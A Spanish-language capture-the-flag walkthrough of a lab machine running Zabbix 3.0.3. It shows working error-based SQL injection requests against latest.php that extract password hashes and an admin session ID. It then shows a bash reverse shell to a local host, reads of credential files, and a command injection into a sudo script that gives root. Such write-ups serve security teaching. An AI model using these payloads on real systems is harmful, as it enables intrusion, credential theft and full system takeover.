# Zabbix

**Dificultad:** Medio

***

### Reconocimiento

Se comprueba conectividad con el objetivo y se realiza un escaneo de servicios para identificar la superficie expuesta.

```bash
ping -c 1 172.17.0.2
nmap -sVC -p22,80,3306,10050,10051 -oN targeted 172.17.0.2
```

El escaneo revela SSH (22), la interfaz web de Zabbix sobre Apache 2.4.33 (80), MariaDB 10.3.23 (3306) y los puertos propios del agente y trapper de Zabbix (10050/10051). La página principal confirma el producto y la versión 3.0.3.

Se enumeran directorios para localizar rutas conocidas de la aplicación:

```bash
ffuf -c -u http://172.17.0.2/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -fs 3189
```

Aparecen los directorios típicos del frontend (`images`, `js`, `styles`, `fonts`, `locale`, `conf`, `include`, `app`, `local`, `server-status`), coherentes con una instalación estándar de Zabbix.

Al entrar en la web, podemos iniciar sesión como guest y extraer la versión de Zabbix: 3.0.3

Con la versión identificada, se buscan exploits públicos:

```bash
searchsploit zabbix 3.0.3
searchsploit -m 40353
```

Se localiza la inyección SQL en `latest.php` (CVE-2016-10134), que afecta a Zabbix 2.2.x y 3.0.x anteriores a 3.0.4 y permite atacar sin autenticación cuando el modo invitado está habilitado.

### Explotación

Se accede al frontend como `guest` (hay que extraer los últimos 16 bits de la cookie de sesión y modificar el campo sid en la consulta) y se confirma la inyección SQL en el parámetro `toggle_ids[]` de `latest.php` usando una función `updatexml()` para provocar errores que reflejen el resultado de la subconsulta:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,user()),0)' --globoff
```

El mensaje `XPATH syntax error: 'zabbix@localhost'` confirma la ejecución de la subconsulta. Se enumeran las bases de datos mediante `information_schema.schemata`:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT schema_name FROM information_schema.schemata LIMIT 0,1)),0)' --globoff
```

Iterando con `LIMIT 1,1` y `LIMIT 2,1` se obtienen `information_schema`, `test` y `zabbix`. Se confirma la base de datos de la aplicación y se enumeran los usuarios:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT alias FROM zabbix.users LIMIT 0,1)),0)' --globoff
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT alias FROM zabbix.users LIMIT 1,1)),0)' --globoff
```

Se obtienen `Admin` y `guest`. Se extraen los hashes de contraseña:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT passwd FROM zabbix.users LIMIT 0,1)),0)' --globoff
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT passwd FROM zabbix.users LIMIT 1,1)),0)' --globoff
```

`Admin` devuelve `6d207ba8a718aebe3e59478197216ba` y `guest` devuelve `d41d8cd98f00b204e9800998ecf8427`, ambos truncados a 31 caracteres por el límite del buffer de error de `updatexml`. El hash de `guest` corresponde al MD5 de cadena vacía, por lo que no es aprovechable. El de `Admin` se completa extrayendo el carácter 32 con `SUBSTRING`:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,SUBSTRING((SELECT passwd FROM zabbix.users LIMIT 0,1),32,1)),0)' --globoff
```

La contraseña de `Admin` seguramente fue diseñada para evitar el atajo de credenciales por defecto, de modo que el cracking del hash no es la vía prevista. Se extrae en su lugar la sesión activa de `Admin` desde la tabla `sessions`:

```bash
curl 'http://172.17.0.2/latest.php?output=ajax&sid=427d70c7e9cbbfa5&favobj=toggle&toggle_open_state=1&toggle_ids[]=updatexml(0,concat(0xa,(SELECT sessionid FROM zabbix.sessions WHERE userid=1 LIMIT 0,1)),0)' --globoff
```

El `sessionid` es un hash de 32 caracteres, por lo que se reconstruye con `SUBSTRING` en dos extracciones de 16 caracteres (offset 1 y 17). Con el valor completo se accede al panel como `Admin` reemplazando la cookie `zbx_sessionid`.

Desde el panel de administración, en `Administration → Scripts`, se crea un script con el comando de reverse shell:

```
bash -c "bash -i >& /dev/tcp/172.17.0.1/443 0>&1"
```

Se ejecuta contra el host local y se recibe la conexión en el puerto 443:

```bash
nc -lvnp 443
```

La sesión resultante corre como el usuario `zabbix` (uid 102), que es el usuario con el que se ejecuta `zabbix_server`.

### Escalada de privilegios

Con la shell como `zabbix`, se revisa la configuración del servidor de Zabbix:

```bash
cat /etc/zabbix/zabbix_server.conf
```

El archivo expone las credenciales de la base de datos (`DBUser=zabbix`, `DBPassword=zabbix`). En el home del usuario aparece una nota que apunta a la tabla de scripts:

```bash
cat /home/zabbix/.nota2.txt
```

La nota indica `mysql -uzabbix -pzabbix no veas la tabla script`. Se accede a MariaDB con esas credenciales:

```bash
mysql -uzabbix -pzabbix
```

Y se consulta la tabla `scripts` en la base de datos `zabbix`:

```sql
use zabbix;
select * from scripts;
```

Entre los scripts aparece uno de mantenimiento cuyo comando lee un secreto y lo usa para autenticarse por SSH como `operador`:

```
sshpass -p "$(cat /var/lib/zabbix/enc/.agent_healthcheck_secret)" ssh -o StrictHostKeyChecking=no operador@127.0.0.1 'sudo /usr/local/bin/agent_healthcheck.sh restart' 2>&1
```

El archivo referenciado está en el home de `zabbix`, por lo que es legible directamente desde la shell:

```bash
cat /var/lib/zabbix/enc/.agent_healthcheck_secret
```

Se obtiene `Qz7mVr2KpT9x`, que es la contraseña del usuario `operador`. Con ella se cambia de usuario:

```bash
su operador
```

Ya como `operador`, se revisa el home y la nota interna:

```bash
pwd
ls
cat nota3.txt
```

La nota indica que el equipo de supervisión tiene una consola de mantenimiento local, que el archivo de configuración pertenece al mismo grupo y que el token está en él. Se lee la configuración de la consola:

```bash
cat /opt/zbx-admin-console/console.conf
```

Se obtiene `TOKEN=f3c8a91b6e0d4772`. El servicio escucha en `127.0.0.1:9001` y ejecuta una shell como el usuario `supervisor` tras validar el token:

```bash
nc 127.0.0.1 9001
```

Se envía el token y se obtiene una shell como `supervisor` (uid 1002). La nota del home de `supervisor` confirma el mecanismo de herencia de descriptores, pero el avance real está en los privilegios sudo del usuario:

```bash
sudo -l
```

`supervisor` puede ejecutar sin contraseña como root el script `/usr/local/sbin/zbx-svc-ctl.sh`. Se revisa su contenido:

```bash
cat /usr/local/sbin/zbx-svc-ctl.sh
```

El script recibe un nombre de servicio y lo pasa a `supervisorctl` mediante `eval`, sin sanear la variable. Eso permite inyectar comandos adicionales. Se aprovecha pasando un nombre de servicio seguido de una shell:

```bash
sudo -u root /usr/local/sbin/zbx-svc-ctl.sh "whoami; bash"
```

`supervisorctl` falla al intentar reiniciar el servicio inexistente `whoami`, pero la segunda instrucción se ejecuta como root. Dentro de la shell resultante, `whoami` devuelve `root`, completando la escalada.

```bash
whoami
root
```
